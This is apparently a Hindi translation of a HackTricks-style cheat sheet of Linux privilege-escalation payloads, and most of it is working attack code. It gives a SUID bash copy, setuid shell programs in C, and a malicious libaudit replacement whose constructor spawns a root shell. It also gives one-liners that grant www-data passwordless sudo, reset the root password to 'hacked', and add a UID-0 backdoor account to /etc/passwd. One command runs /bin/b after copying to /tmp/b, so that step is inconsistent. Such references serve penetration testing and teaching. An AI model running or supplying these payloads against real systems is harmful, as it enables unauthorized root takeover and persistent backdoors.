# <span class="translation-source-anchor" id="payloads-to-execute"></span>चलाने के लिए पेलोड

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="bash"></span>बैश

`bash -p` विशेषाधिकार प्राप्त मोड सक्षम करता है: जब Bash अलग-अलग वास्तविक और प्रभावी ID के साथ शुरू होता है, तो यह प्रभावी ID को वास्तविक ID पर रीसेट नहीं करता। परिणामी शेल फिर भी कॉलर के मौजूदा क्रेडेंशियल पर निर्भर करता है।<sup>[[1]](#references)[[3]](#references)</sup>

```bash
cp /bin/bash /tmp/b && chmod +s /tmp/b
/bin/b -p #Maintains root privileges from suid, working in debian & buntu
```

## C

`setresuid` अनुमति होने पर वास्तविक, प्रभावी और सहेजी गई ID बदलता है, जबकि `setuid` प्रभावी ID बदलता है और विशेषाधिकार प्राप्त कॉलर के लिए वास्तविक और सहेजी गई ID भी सेट कर सकता है। `execve` वर्तमान प्रक्रिया इमेज को अनुरोधित प्रोग्राम से बदलता है।<sup>[[2]](#references)[[3]](#references)[[4]](#references)</sup> इन उदाहरणों में रिटर्न-वैल्यू की जाँच शामिल नहीं है; UID 0 के लिए भी दोनों क्रेडेंशियल कॉल विफल हो सकते हैं।<sup>[[2]](#references)[[3]](#references)</sup>

```c
//gcc payload.c -o payload
int main(void){
    setresuid(0, 0, 0); //Set as user suid user
    system("/bin/sh");
    return 0;
}
```

```c
//gcc payload.c -o payload
#include <stdio.h>
#include <unistd.h>
#include <sys/types.h>

int main(){
    setuid(getuid());
    system("/bin/bash");
    return 0;
}
```

```c
// Privesc to user id: 1000
#define _GNU_SOURCE
#include <stdlib.h>
#include <unistd.h>

int main(void) {
    char *const paramList[10] = {"/bin/bash", "-p", NULL};
    const int id = 1000;
    setresuid(id, id, id);
    execve(paramList[0], paramList, NULL);
    return 0;
}
```

## <span class="translation-source-anchor" id="overwriting-a-file-to-escalate-privileges"></span>विशेषाधिकार बढ़ाने के लिए फ़ाइल को अधिलेखित करना

### <span class="translation-source-anchor" id="common-files"></span>आम फ़ाइलें

ये स्थानीय विशेषाधिकार-नियंत्रण की आम फ़ाइलें और इंटरफ़ेस हैं: `/etc/passwd` में सात फ़ील्ड वाले खाता रिकॉर्ड संग्रहीत होते हैं, `/etc/shadow` में वैकल्पिक एन्क्रिप्ट किए गए पासवर्ड डेटा का संग्रह होता है, `sudoers` sudo विशेषाधिकार और `NOPASSWD` जैसे टैग परिभाषित करता है, और Docker का डिफ़ॉल्ट डेमन एंडपॉइंट `/var/run/docker.sock` पर मौजूद Unix सॉकेट है; उस सॉकेट तक पहुँच से उसके होस्ट पर रूट-स्तर का नियंत्रण मिल सकता है।<sup>[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)</sup>

- _/etc/passwd_ में पासवर्ड के साथ उपयोगकर्ता जोड़ें
- _/etc/shadow_ में पासवर्ड बदलें
- _/etc/sudoers_ में उपयोगकर्ता को sudoers में जोड़ें
- Docker सॉकेट के ज़रिए Docker का दुरुपयोग करें, जो आमतौर पर _/run/docker.sock_ या _/var/run/docker.sock_ में होता है

### <span class="translation-source-anchor" id="overwriting-a-library"></span>लाइब्रेरी को अधिलेखित करना

जाँचें कि कोई बाइनरी किन साझा लाइब्रेरी का उपयोग करती है; इस उदाहरण में, `ldd` से `/bin/su` की जाँच करें।<sup>[[9]](#references)</sup>

```bash
ldd /bin/su
        linux-vdso.so.1 (0x00007ffef06e9000)
        libpam.so.0 => /lib/x86_64-linux-gnu/libpam.so.0 (0x00007fe473676000)
        libpam_misc.so.0 => /lib/x86_64-linux-gnu/libpam_misc.so.0 (0x00007fe473472000)
        libaudit.so.1 => /lib/x86_64-linux-gnu/libaudit.so.1 (0x00007fe473249000)
        libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007fe472e58000)
        libdl.so.2 => /lib/x86_64-linux-gnu/libdl.so.2 (0x00007fe472c54000)
        libcap-ng.so.0 => /lib/x86_64-linux-gnu/libcap-ng.so.0 (0x00007fe472a4f000)
        /lib64/ld-linux-x86-64.so.2 (0x00007fe473a93000)
```

`ldd` साझा-ऑब्जेक्ट निर्भरताएँ दिखाता है, जबकि डायनेमिक लिंकर रनटाइम पर उन्हें लोड करने के लिए ELF मेटाडेटा और अपने खोज नियमों का उपयोग करता है।<sup>[[9]](#references)[[10]](#references)</sup>

किसी संभावित उम्मीदवार की जाँच के लिए, `objdump -T` का उपयोग करके `su` की डायनेमिक सिंबल टेबल प्रिंट करें और ऑडिट नामों को फ़िल्टर करें।<sup>[[11]](#references)</sup>

```bash
objdump -T /bin/su | grep audit
0000000000000000      DF *UND*  0000000000000000              audit_open
0000000000000000      DF *UND*  0000000000000000              audit_log_user_message
0000000000000000      DF *UND*  0000000000000000              audit_log_acct_message
000000000020e968 g    DO .bss   0000000000000004  Base        audit_fd
```

`audit_open`, `audit_log_user_message`, और `audit_log_acct_message`, libaudit फ़ंक्शन हैं; इस आउटपुट में `audit_fd` को `su` के `.bss` में परिभाषित डेटा ऑब्जेक्ट के रूप में दिखाया गया है।<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup> प्रतिस्थापन लाइब्रेरी को उन अपरिभाषित सिंबल के लिए संगत परिभाषाएँ एक्सपोर्ट करनी होंगी जिन्हें लोडर हल करता है; फ़ंक्शन/डेटा ABI में बेमेल होने पर भी, उन सिंबल के रिलोकेट या कॉल किए जाने पर प्रक्रिया विफल हो सकती है।<sup>[[10]](#references)[[11]](#references)</sup>

GCC का `constructor` एट्रिब्यूट समर्थित टारगेट पर `main` से पहले `inject` को अपने-आप कॉल करवाता है।<sup>[[15]](#references)</sup>

```c
#include<stdio.h>
#include<stdlib.h>
#include<unistd.h>

//gcc -shared -o /lib/x86_64-linux-gnu/libaudit.so.1 -fPIC inject.c

int audit_open;
int audit_log_acct_message;
int audit_log_user_message;
int audit_fd;

void inject()__attribute__((constructor));

void inject()
{
    setuid(0);
    setgid(0);
    system("/bin/bash");
}
```

यदि किसी विशेषाधिकार-प्राप्त **`/bin/su`** प्रक्रिया द्वारा प्रतिस्थापन सफलतापूर्वक लोड हो जाता है, तो यह कंस्ट्रक्टर उस प्रक्रिया के विशेषाधिकारों के साथ **`/bin/bash`** शुरू कर सकता है; सटीक परिणाम पर्यावरण पर निर्भर करता है।<sup>[[10]](#references)[[15]](#references)</sup>

## <span class="translation-source-anchor" id="scripts"></span>स्क्रिप्ट

क्या आप रूट से कुछ निष्पादित करवा सकते हैं?

`sudoers` नीति प्रविष्टियों में `NOPASSWD` टैग का उपयोग करता है, `chpasswd` मानक इनपुट से `user:password` युग्म पढ़ता है, और `/etc/passwd` में कोलन से अलग किए गए सात खाता फ़ील्ड होते हैं; निम्नलिखित उदाहरण मानते हैं कि संबंधित फ़ाइलें उन्हें चलाने वाली प्रक्रिया द्वारा लिखने योग्य हैं।<sup>[[5]](#references)[[6]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="www-data-to-sudoers"></span>**www-data को sudoers में जोड़ें**

```bash
echo 'chmod 777 /etc/sudoers && echo "www-data ALL=NOPASSWD:ALL" >> /etc/sudoers && chmod 440 /etc/sudoers' > /tmp/update
```

### <span class="translation-source-anchor" id="change-root-password"></span>**रूट पासवर्ड बदलें**

```bash
echo "root:hacked" | chpasswd
```

### <span class="translation-source-anchor" id="add-new-root-user-to-etcpasswd"></span>/etc/passwd में नया रूट उपयोगकर्ता जोड़ें

अंतिम पेलोड ऐसे लक्ष्य पर निर्भर करता है जो जनरेट किए गए `crypt` हैश को स्वीकार करता हो: Debian का `mkpasswd -m sha-512` SHA-512 crypt (`$6$`) पर मैप होता है, जबकि OpenSSL का `passwd -1 -salt` MD5-आधारित BSD एल्गोरिदम (`$1$`) का उपयोग करता है।<sup>[[17]](#references)[[18]](#references)</sup>

```bash
echo hacker:$((mkpasswd -m SHA-512 myhackerpass || openssl passwd -1 -salt mysalt myhackerpass || echo '$1$mysalt$7DTZJIc9s6z60L6aj0Sui.') 2>/dev/null):0:0::/:/bin/bash >> /etc/passwd
```

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Set Builtin (Bash संदर्भ पुस्तिका)](https://www.gnu.org/s/bash/manual/html_node/The-Set-Builtin.html)
- [2] [setresuid(2) — Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man2/setresuid.2.html)
- [3] [setuid(2) — Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man2/setuid.2.html)
- [4] [execve(2) — Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man2/execve.2.html)
- [5] [passwd(5) — Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man5/passwd.5.html)
- [6] [sudoers(5) — Debian मैनपेज](https://manpages.debian.org/testing/sudo/sudoers.5.en.html)
- [7] [Docker डेमॉन सॉकेट को सुरक्षित रखें](https://docs.docker.com/engine/security/protect-access/)
- [8] [dockerd — Docker दस्तावेज़](https://docs.docker.com/reference/cli/dockerd/)
- [9] [ldd(1) — Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man1/ldd.1.html)
- [10] [ld.so(8) — Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [11] [objdump (GNU बाइनरी यूटिलिटीज़)](https://sourceware.org/binutils/docs/binutils/objdump.html)
- [12] [audit_open(3) — Debian मैनपेज](https://manpages.debian.org/trixie/libaudit-dev/audit_open.3.en.html)
- [13] [audit_log_user_message(3) — Debian मैनपेज](https://manpages.debian.org/testing/libaudit-dev/audit_log_user_message.3.en.html)
- [14] [audit_log_acct_message(3) — Debian मैनपेज](https://manpages.debian.org/testing/libaudit-dev/audit_log_acct_message.3.en.html)
- [15] [सामान्य विशेषताएँ (GNU कंपाइलर संग्रह का उपयोग)](https://gcc.gnu.org/onlinedocs/gcc/Common-Attributes.html)
- [16] [chpasswd(8) — Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man8/chpasswd.8.html)
- [17] [mkpasswd.c — Debian स्रोत](https://sources.debian.org/src/whois/5.5.17/mkpasswd.c)
- [18] [openssl-passwd — OpenSSL दस्तावेज़](https://docs.openssl.org/master/man1/openssl-passwd/)

{{#include ../../banners/hacktricks-training.md}}
